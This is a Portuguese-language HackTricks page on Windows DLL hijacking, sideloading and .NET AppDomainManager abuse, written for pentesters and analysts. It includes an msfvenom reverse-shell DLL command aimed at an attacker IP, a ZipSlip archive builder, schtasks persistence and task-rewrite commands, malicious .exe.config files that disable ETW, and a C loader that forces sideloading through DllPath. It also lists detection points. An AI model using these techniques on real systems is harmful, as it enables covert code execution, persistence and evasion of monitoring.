# <span class="translation-source-anchor" id="dll-hijacking"></span>Sequestro de DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informações básicas

O sequestro de DLL consiste em manipular um aplicativo confiável para que carregue uma DLL maliciosa. Esse termo abrange várias táticas, como **falsificação, injeção e carregamento lateral de DLL**. É usado principalmente para execução de código e obtenção de persistência e, menos frequentemente, para escalonamento de privilégios. Apesar do foco no escalonamento neste caso, o método de sequestro permanece o mesmo, independentemente do objetivo.

### <span class="translation-source-anchor" id="common-techniques"></span>Técnicas comuns

Vários métodos são usados para sequestrar DLLs, e a eficácia de cada um depende da estratégia de carregamento de DLLs do aplicativo:<sup>[[4]](#references)</sup>

1. **Substituição de DLL**: trocar uma DLL legítima por uma maliciosa, opcionalmente usando o proxy de DLL para preservar a funcionalidade da DLL original.
2. **Sequestro da ordem de pesquisa de DLLs**: colocar a DLL maliciosa em um caminho de pesquisa anterior ao da legítima, explorando o padrão de pesquisa do aplicativo.
3. **Sequestro de DLL fantasma**: criar uma DLL maliciosa para que um aplicativo a carregue, acreditando que ela seja uma DLL necessária, mas inexistente.
4. **Redirecionamento de DLL**: modificar parâmetros de pesquisa, como `%PATH%` ou arquivos `.exe.manifest` / `.exe.local`, para direcionar o aplicativo à DLL maliciosa.
5. **Substituição de DLL no WinSxS**: substituir a DLL legítima por uma maliciosa no diretório WinSxS, um método frequentemente associado ao carregamento lateral de DLLs.
6. **Sequestro de DLL por caminho relativo**: colocar a DLL maliciosa em um diretório controlado pelo usuário junto com o aplicativo copiado, de forma semelhante às técnicas de execução por proxy binário.

Um aplicativo também pode implementar seu **próprio carregador de DLL**. Um processo privilegiado pode enumerar um diretório filho, como `Libraries` ou `Plugins`, e passar uma DLL selecionada para um processo auxiliar, independentemente da ordem normal de pesquisa de DLLs do Windows. Se outra conta puder criar arquivos exatamente nesse diretório, considere isso uma pista para investigação: confirme a identidade do processo, a ACL efetiva do diretório, a regra de seleção de arquivos e se há uma operação de carregamento acessível. Um diretório gravável ao lado de um executável não comprova que o processo carregue DLLs desse diretório.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Enxerto de importações em PE após a instalação

O carregamento lateral clássico deixa o PE confiável inalterado e vence a resolução de nomes de DLL. Já o **enxerto de importações** modifica um PE que já foi carregado pelo programa confiável. O invasor adiciona um descritor de importação e as entradas associadas de pesquisa/IAT para uma DLL sob seu controle. Quando o Windows resolve recursivamente essa dependência, ele mapeia a DLL adicionada e executa seu código de inicialização dentro do processo que, de resto, é legítimo. Isso é uma modificação de um PE em disco, não a mesma operação que substituir um ponteiro de função da IAT em uso por um hook em tempo de execução.<sup>[[31]](#references)[[32]](#references)</sup>

O PE modificado pode ser uma DLL intermediária do fornecedor, em vez do executável iniciado pelo usuário ou pelo Agendador de Tarefas. Uma cadeia reutilizável é:<sup>[[32]](#references)</sup>

1. Copie o executável legítimo e suas dependências para um diretório controlado pelo invasor.
2. Altere as estruturas de importação de uma dependência para que façam referência à DLL maliciosa, mantendo as exportações esperadas e o comportamento normal da dependência.
3. Configure uma tarefa de execução automática ou agendada para iniciar o executável legítimo. O carregador mapeia a dependência alterada e, em seguida, a DLL recém-importada. Consulte [Escalonamento de privilégios com Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) para enumerar tarefas.
4. Evite executar tarefas dispendiosas em `DllMain`; o carregador observado criou uma thread de trabalho e continuou a descriptografia em etapas nela.

Isso difere de um comprometimento da cadeia de suprimentos do lado do fornecedor quando o pacote do fornecedor está limpo e a modificação da importação ocorre após a instalação. Faça a triagem de todos os módulos no diretório preparado, não apenas do EXE hospedeiro: compare as listas de importação e os hashes das dependências com uma instalação confiável, verifique as assinaturas e investigue binários de fornecedores iniciados em locais graváveis inesperados, como `C:\ProgramData`. Uma tarefa agendada que aponta para um atualizador ou relator de falhas copiado para um diretório desse tipo é um ponto de investigação particularmente útil.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Sequestro de AppDomainManager (`<exe>.config` + assembly do invasor)

O sideloading clássico de DLL não é a única maneira de fazer um processo confiável do **.NET Framework** carregar código do invasor. Se o executável de destino for um aplicativo **gerenciado** , o CLR também consulta um **arquivo de configuração do aplicativo** com o nome do executável (por exemplo, `Setup.exe.config`). Esse arquivo pode definir um **AppDomainManager** personalizado. Se a configuração apontar para um assembly controlado pelo invasor, colocado ao lado do EXE, o CLR o carregará **antes do fluxo normal de execução do aplicativo** e o executará dentro do processo confiável.<sup>[[24]](#references)</sup>

De acordo com o esquema de configuração do .NET Framework da Microsoft, `<appDomainManagerAssembly>` e `<appDomainManagerType>` precisam estar presentes para que o gerenciador personalizado seja usado.<sup>[[16]](#references)[[17]](#references)</sup>

Configuração mínima:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Gerenciador mínimo:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Observações práticas:
- Esta técnica é específica do **.NET Framework** . Ela depende da análise da configuração do CLR, não da ordem de pesquisa de DLL do Win32.
- O host precisa ser realmente um **EXE gerenciado**. Triagem rápida: `sigcheck -m target.exe`, `corflags target.exe` ou verifique se há um **cabeçalho de runtime do CLR** nos metadados do PE.
- O nome do arquivo de configuração precisa corresponder exatamente ao nome do executável (`<binary>.config`) e, em geral, fica **ao lado do EXE**.
- Isso é útil com **binários assinados da Microsoft ou de fornecedores** , porque o EXE confiável permanece intacto enquanto o assembly gerenciado malicioso é executado no próprio processo.
- Se você já tiver um diretório gravável de instalação ou atualização, o sequestro de AppDomainManager pode ser usado como **primeira etapa**, seguido por sideloading clássico de DLL ou carregamento reflexivo nas etapas posteriores.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Tipo AppDomainManager assinado como mecanismo de configuração

O sequestro de configuração habitual do AppDomainManager descrito acima aponta para um assembly do invasor. Outro caminho do .NET Framework usa um **assembly assinado**, preparado junto ao host ou resolvível de outra forma, cujo tipo de gerenciador lê dados auxiliares controlados pelo invasor. O invasor ainda precisa controlar o `.exe.config` adjacente ao host gerenciado e os arquivos secundários; a assinatura do assembly selecionado não torna segura a entrada de configuração. O mecanismo de configuração é um comportamento estabelecido do AppDomainManager, enquanto o encadeamento de tipos assinados descrito abaixo foi observado na análise do NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

Nessa cadeia, a configuração seleciona `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` de `Microsoft.HostIntegration.Connectors`. Durante a inicialização, ela procura `fabric.config` no diretório do aplicativo. Uma entrada `customType` nomeia `System.Resources.ResXResourceSet` e fornece `Resources.resx` como argumento do construtor, chegando a um analisador de recursos sem distribuir uma DLL gerenciadora criada pelo invasor. Isso exige que o assembly assinado relacionado ao AppFabric e as classes de framework nomeadas sejam resolvidos no alvo; não é uma característica universal de qualquer EXE gerenciado.<sup>[[35]](#references)</sup> Um AppDomainManager configurado também exige um aplicativo de confiança total; caso contrário, o CLR lança `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

O conteúdo de `Resources.resx` é o ponto de desserialização, não apenas um arquivo de dados; consulte [RESX para BinaryFormatter e XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Na etapa relatada, o carregador XAML também derivava sua chave AES do hash SHA-256 da **linha de comando completa do host em letras minúsculas** e usava os primeiros 16 bytes do blob decodificado como IV. Portanto, reproduzir os arquivos com uma linha de comando diferente faz a descriptografia falhar antes que o próximo XAML seja carregado.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager como downloader + inicialização de tarefa agendada

Um padrão prático de intrusão é combinar o EXE gerenciado confiável com um `*.config` malicioso e uma DLL AppDomainManager maliciosa que atua apenas como um **pequeno inicializador**:<sup>[[25]](#references)</sup>

1. O usuário inicia um instalador ou atualizador .NET assinado de um local plausível, como `%USERPROFILE%\Downloads`.
2. O arquivo de configuração adjacente faz com que o CLR carregue o assembly do invasor **antes** do início da lógica legítima do aplicativo.
3. O gerenciador malicioso executa uma **verificação de caminho** (por exemplo, só continua se o EXE do host estiver sendo executado em `Downloads` e só permite que o segundo estágio seja executado em `%LOCALAPPDATA%`).
4. Se a verificação for aprovada, ele baixa a carga útil real para um caminho gravável pelo usuário, como `%LOCALAPPDATA%\PerfWatson2.exe`, e estabelece persistência com uma tarefa agendada.

Por que essa variante importa:
- O EXE do host assinado permanece inalterado, portanto a triagem que verifica apenas o hash do binário principal pode não detectar o comprometimento.
- A **antianálise baseada em caminho** simples é comum: mover o trio ZIP/EXE/DLL para a Área de Trabalho, Temp ou um caminho de sandbox pode interromper intencionalmente a cadeia.
- A DLL AppDomainManager do primeiro estágio pode permanecer pequena e discreta enquanto o implante real é baixado posteriormente.

Exemplo mínimo de persistência frequentemente observado com esse padrão:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` significa **maior nível disponível** para esse usuário/sessão; por si só, não garante elevação para SYSTEM.
- Essa técnica costuma ser mais bem categorizada como **execução/persistência por abuso de configuração do .NET** do que como sequestro clássico da ordem de busca de DLLs ausentes, embora os operadores frequentemente encadeiem ambas.

Pontos de detecção:
- Executáveis .NET assinados iniciados de **caminhos de extração de ZIP**, `Downloads`, `%TEMP%` ou outras pastas graváveis pelo usuário, com um **no mesmo diretório** `<exe>.config`.
- Novas tarefas agendadas cuja ação aponta para `%LOCALAPPDATA%`, `%APPDATA%` ou `Downloads` e cujos nomes imitam atualizadores de navegadores/fornecedores.
- Processos de bootstrap gerenciados e de curta duração que baixam imediatamente outro EXE e, em seguida, iniciam `schtasks.exe`.
- Amostras que encerram a execução precocemente, a menos que o caminho do executável corresponda a um diretório esperado do perfil do usuário.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Sequestro de uma tarefa agendada existente para reiniciar a cadeia de sideloading

Para obter persistência, não procure apenas por **criar uma nova tarefa**. Alguns grupos de intrusão esperam até que um instalador legítimo crie uma **tarefa normal de atualização** e então **reescrevem a ação da tarefa** , mantendo familiares aos defensores o nome, o autor e o gatilho existentes.

Fluxo de trabalho reutilizável:
1. Instale/execute o software legítimo e identifique a tarefa que ele normalmente cria.
2. Exporte o XML da tarefa e anote os valores atuais de `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Substitua apenas a ação para que a tarefa inicie seu **EXE host confiável** a partir de um diretório de preparação gravável pelo usuário, que então carrega lateralmente ou por AppDomain a carga útil real.
4. Registre novamente o mesmo nome de tarefa, em vez de criar um novo artefato de persistência óbvio.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Por que isso é mais furtivo:
- O nome da tarefa ainda pode parecer legítimo (por exemplo, o de um atualizador de fornecedor).
- O **serviço do Agendador de Tarefas** a inicia; por isso, a validação do processo pai/ancestral costuma identificar a cadeia de agendamento esperada, em vez de `explorer.exe`.
- Equipes de DFIR que procuram apenas **novos nomes de tarefas** podem não perceber uma tarefa cujo registro já existia, mas cuja ação agora aponta para `%LOCALAPPDATA%`, `%APPDATA%` ou outro caminho controlado pelo invasor.

Pistas rápidas para a investigação:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Compare o XML de `C:\Windows\System32\Tasks\*` e os metadados `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` com uma linha de base.
- Gere um alerta quando uma **tarefa de atualização com aparência de fornecedor** for executada a partir de **diretórios graváveis pelo usuário** ou iniciar um EXE .NET com um arquivo `*.config` no mesmo diretório.

> [!TIP]
> Para ver uma cadeia passo a passo que combina preparação em HTML, configurações AES-CTR e implantes .NET com sideloading de DLL, consulte o fluxo de trabalho abaixo.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Vinculação de uma etapa carregada lateralmente à linha de comando do serviço

Uma DLL carregada lateralmente pode exigir mais do que o nome esperado do EXE host e da DLL. A Mandiant descreveu um carregador que vincula a descriptografia da carga útil a um argumento de linha de comando e ao nome do executável host.<sup>[[33]](#references)</sup> Em uma cadeia posterior baseada em serviço, um host legítimo copiado carregou um `mscoree.dll` adjacente, que exportava `LockClrVersion` e descriptografava sua etapa incorporada somente após derivar uma chave AES-128 do argumento do serviço e do nome base do executável host. Cada entrada era truncada ou preenchida com NUL até 16 bytes; a chave, calculada byte a byte, era `argument XOR embedded_key XOR executable_basename`; em seguida, a carga útil era descriptografada com AES-CBC, sem preenchimento. Renomear o host ou iniciá-lo sem o argumento esperado altera a chave e impede a descriptografia desta etapa, mesmo que a DLL ainda seja carregada. Preserve o argumento exato da linha de comando e o nome base ao reproduzir ou analisar esta variante.<sup>[[34]](#references)</sup>

Este é um **gate de payload sobreposto ao carregamento lateral comum de DLL**, não uma nova regra de ordem de pesquisa de DLL nem, por si só, um mecanismo de elevação de privilégios. O contexto de segurança do serviço determina o nível de privilégio resultante. O [fluxo de trabalho de C2 com arquivos/issues do GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) documenta separadamente o transporte posterior.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Localizar DLLs ausentes

A maneira mais comum de encontrar DLLs ausentes em um sistema é executar o [Procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon), da Sysinternals, **definindo** os **2 filtros a seguir**:

![Técnicas comuns - Localizar DLLs ausentes: A maneira mais comum de encontrar DLLs ausentes em um sistema é executar o Procmon, da Sysinternals, definindo os 2 filtros a seguir](<../../../images/image (961).png>)

![Técnicas comuns - Localizar DLLs ausentes: A maneira mais comum de encontrar DLLs ausentes em um sistema é executar o Procmon, da Sysinternals, definindo os 2 filtros a seguir](<../../../images/image (230).png>)

e mostrar apenas a **Atividade do sistema de arquivos**:

![Técnicas comuns - Localizar DLLs ausentes: e mostrar apenas a Atividade do sistema de arquivos](<../../../images/image (153).png>)

Se estiver procurando **DLLs ausentes em geral** , **deixe** isso em execução por alguns **segundos**.\
Se estiver procurando uma **DLL ausente em um executável específico**, defina outro filtro, como **"Nome do processo" "contém" `<exec name>`**, execute-o e pare de capturar eventos.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Explorando DLLs ausentes

Para elevar privilégios, procure uma **DLL que um processo privilegiado tenta carregar** de um local no qual você possa gravar. Isso pode acontecer quando você controla um diretório pesquisado antes do diretório que contém a DLL legítima ou quando a DLL solicitada não existe e você pode gravar em um dos diretórios pesquisados.

### <span class="translation-source-anchor" id="dll-search-order"></span>Ordem de pesquisa de DLL

**Na** [**documentação da Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching), **você pode descobrir como as DLLs são carregadas especificamente.**

Os **aplicativos do Windows** procuram DLLs seguindo um conjunto de **caminhos de pesquisa predefinidos**, em uma sequência específica. O sequestro de DLL ocorre quando uma DLL maliciosa é colocada estrategicamente em um desses diretórios, garantindo que seja carregada antes da DLL legítima. Uma forma de evitar isso é garantir que o aplicativo use caminhos absolutos ao fazer referência às DLLs necessárias.

Veja abaixo a **ordem de pesquisa de DLL em sistemas de 32 bits** :

1. O diretório de onde o aplicativo foi carregado.
2. O diretório do sistema. Use a função [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) para obter o caminho desse diretório.(_C:\Windows\System32_)
3. O diretório do sistema de 16 bits. Não há nenhuma função que obtenha o caminho desse diretório, mas ele é pesquisado. (_C:\Windows\System_)
4. O diretório do Windows. Use a função [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) para obter o caminho desse diretório.
   1. (_C:\Windows_)
5. O diretório atual.
6. Os diretórios listados na variável de ambiente PATH. Observe que isso não inclui o caminho por aplicativo especificado pela chave de registro **App Paths** . A chave **App Paths** não é usada ao calcular o caminho de pesquisa de DLLs.

Essa é a ordem de pesquisa **padrão** com **SafeDllSearchMode** habilitado. Quando ele está desabilitado, o diretório atual sobe para o segundo lugar. Para desabilitar esse recurso, crie o valor de registro **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** e defina-o como 0 (o padrão é habilitado).

Se a função [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) for chamada com **LOAD_WITH_ALTERED_SEARCH_PATH** , a pesquisa começa no diretório do módulo executável que **LoadLibraryEx** está carregando.

Por fim, uma DLL pode ser carregada pelo caminho absoluto, em vez de pelo nome. Nesse caso, o Windows procura a própria DLL somente nesse caminho; as dependências solicitadas pelo nome ainda seguem a ordem de pesquisa aplicável.

Há outras maneiras de alterar a ordem de pesquisa, mas não vou explicá-las aqui.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Encadear uma gravação arbitrária de arquivo a um sequestro de DLL ausente

**Técnica relacionada:** [alternância de ponto de montagem com oplock para contornar uma ação de correção privilegiada](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Use filtros do **ProcMon** (`Process Name` = EXE alvo, `Path` termina com `.dll`, `Result` = `NAME NOT FOUND`) para coletar os nomes de DLLs que o processo procura, mas não encontra.<sup>[[14]](#references)</sup>
2. Se o binário for executado em uma **agenda/como serviço**, colocar uma DLL com um desses nomes no **diretório do aplicativo** (entrada nº 1 na ordem de pesquisa) fará com que ela seja carregada na próxima execução. Em um caso envolvendo um scanner .NET, o processo procurou `hostfxr.dll` em `C:\samples\app\` antes de carregar a cópia verdadeira de `C:\Program Files\dotnet\fxr\...`.
3. Crie uma DLL de payload (por exemplo, um shell reverso) com qualquer exportação: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Se sua primitiva for uma **gravação arbitrária no estilo ZipSlip**, crie um ZIP cuja entrada escape do diretório de extração para que a DLL seja colocada na pasta do aplicativo:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Entregue o arquivo ao diretório compartilhado/caixa de entrada monitorado; quando a tarefa agendada reiniciar o processo, ele carregará a DLL maliciosa e executará seu código como a conta de serviço.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Posicionamento orientado por configuração em um diretório de carregamento lateral de DLL

Uma **configuração de recursos** obtida remotamente, e não apenas um manifesto de atualização de executável, pode determinar onde um cliente salva os arquivos baixados. Nas versões afetadas do Sogou Input Method para Windows anteriores à 16.10, `SGTool.exe --appid=scdreg -update` obtinha por HTTP a configuração dos ícones do dicionário com a identidade visual da marca. A resposta usava AES-256-CBC com uma chave e um IV incorporados em `SGTool.exe`, portanto a criptografia não autenticava o servidor. Um invasor que controlasse a resolução DNS ou a resposta HTTP poderia fornecer uma configuração criptografada substituta. Os URLs de download, os valores `md5` correspondentes e os campos de destino `icon` poderiam ser alterados em conjunto; a soma de verificação validava os arquivos escolhidos pelo invasor, e não a origem do fornecedor.<sup>[[36]](#references)</sup>

Rastreie o **campo de configuração → arquivo salvo → gatilho de execução**. Nesse caso, as entradas de ícone forjadas salvaram um executável assinado como `\SogouInput\Components\SogouComMgr.exe` e uma DLL como `\SogouInput\Components\libcef.dll`. Uma instalação ou carregamento posterior de um componente iniciou o gerenciador substituído, que carregou a DLL adjacente. Como alternativa, o gerenciador legítimo poderia iniciar o executável auxiliar preparado em um diretório versionado `\Components\biz_center\<version_number>\` ao processar `-invoke BizCenterComBundle BizCenterCom`; o auxiliar então carregaria lateralmente a DLL vizinha. Essas rotas não podem ser usadas simultaneamente: a primeira substitui o gerenciador necessário para a segunda. Ambas podem interromper o funcionamento do aplicativo, e uma nova versão do componente pode contornar o diretório versionado preparado. A execução ocorre no contexto do componente, não necessariamente com privilégios elevados. Para a questão relacionada ao limite de metadados/soma de verificação sem autenticação, consulte [sequestro do atualizador automático](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Forçar o carregamento lateral por meio de RTL_USER_PROCESS_PARAMETERS.DllPath

Uma maneira avançada de influenciar deterministicamente o caminho de pesquisa de DLL de um processo recém-criado é definir o campo DllPath em RTL_USER_PROCESS_PARAMETERS ao criar o processo com as APIs nativas do ntdll. Ao fornecer aqui um diretório controlado pelo invasor, é possível forçar um processo-alvo que resolva uma DLL importada pelo nome (sem caminho absoluto e sem usar os sinalizadores de carregamento seguro) a carregar uma DLL maliciosa desse diretório.

Ideia principal
- Crie os parâmetros do processo com RtlCreateProcessParametersEx e forneça um DllPath personalizado que aponte para a pasta sob seu controle (por exemplo, o diretório onde está seu dropper/descompactador).
- Crie o processo com RtlCreateUserProcess. Quando o binário-alvo resolver uma DLL pelo nome, o carregador consultará o DllPath fornecido durante a resolução, permitindo um carregamento lateral confiável mesmo quando a DLL maliciosa não estiver no mesmo diretório do EXE-alvo.

Notes/limitations
- Isso afeta o processo filho que está sendo criado; é diferente de SetDllDirectory, que afeta apenas o processo atual.
- O alvo precisa importar uma DLL ou carregá-la com LoadLibrary pelo nome (sem caminho absoluto e sem usar LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- KnownDLLs e caminhos absolutos codificados não podem ser sequestrados. Exportações encaminhadas e SxS podem alterar a precedência.

Exemplo mínimo em C (ntdll, strings largas, tratamento de erros simplificado):

<details>
<summary>Exemplo completo em C: forçar o carregamento lateral de DLL por meio de RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Exemplo de uso operacional
- Coloque uma xmllite.dll maliciosa (que exporte as funções necessárias ou faça proxy para a DLL real) no diretório DllPath.
- Inicie um binário assinado conhecido por procurar xmllite.dll pelo nome usando a técnica acima. O carregador resolve a importação pelo DllPath fornecido e carrega lateralmente sua DLL.

Observou-se essa técnica em uso real para impulsionar cadeias de carregamento lateral em várias etapas: um iniciador inicial solta uma DLL auxiliar, que então inicia um binário assinado pela Microsoft e suscetível a sequestro, com um DllPath personalizado para forçar o carregamento da DLL do invasor a partir de um diretório de preparação.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Sequestro de AppDomainManager do .NET por meio de `.exe.config`

Para alvos do **.NET Framework** , é possível fazer carregamento lateral **antes de `Main()`** sem alterar a memória, abusando do arquivo **`.exe.config`** adjacente ao aplicativo. Em vez de depender apenas da ordem de pesquisa de DLL do Win32, o invasor coloca um EXE .NET legítimo ao lado de um arquivo de configuração malicioso e de um ou mais assemblies controlados pelo invasor.

Como a cadeia funciona:<sup>[[15]](#references)[[22]](#references)</sup>
1. O EXE hospedeiro inicia e o **CLR lê `<exe>.config`**.
2. A configuração define **`<appDomainManagerAssembly>`** e **`<appDomainManagerType>`** para que o runtime instancie um `AppDomainManager` controlado pelo atacante.
3. O gerenciador malicioso obtém **execução antes de `Main()`** dentro do processo hospedeiro confiável.
4. A mesma configuração pode forçar o CLR a resolver primeiro os assemblies locais (por exemplo, `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) e pode enfraquecer a validação/telemetria do runtime sem aplicação de patches em linha.

Padrão típico de campanhas (o aninhamento exato pode variar conforme a diretiva/versão do CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Por que isso é útil:
- **`<probing privatePath="."/>`** mantém a resolução de assemblies no diretório do aplicativo, transformando a pasta em uma superfície previsível para sideloading.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** transferem a execução para o código do atacante durante a inicialização do CLR, antes da execução da lógica legítima do aplicativo.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** pode permitir que um aplicativo de confiança total carregue assemblies não assinados ou adulterados sem falha na validação de strong name.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** evita redirecionamentos da política do publicador para assemblies mais recentes.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** torna a seleção do runtime mais determinística.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** é especialmente interessante porque o **CLR desativa sua própria visibilidade de ETW** por meio da configuração, em vez de o implante aplicar um patch em `EtwEventWrite` na memória.

Padrão operacional observado em campanhas recentes:
- Estágio 1: instala `setup.exe`, `setup.exe.config` e assemblies locais.
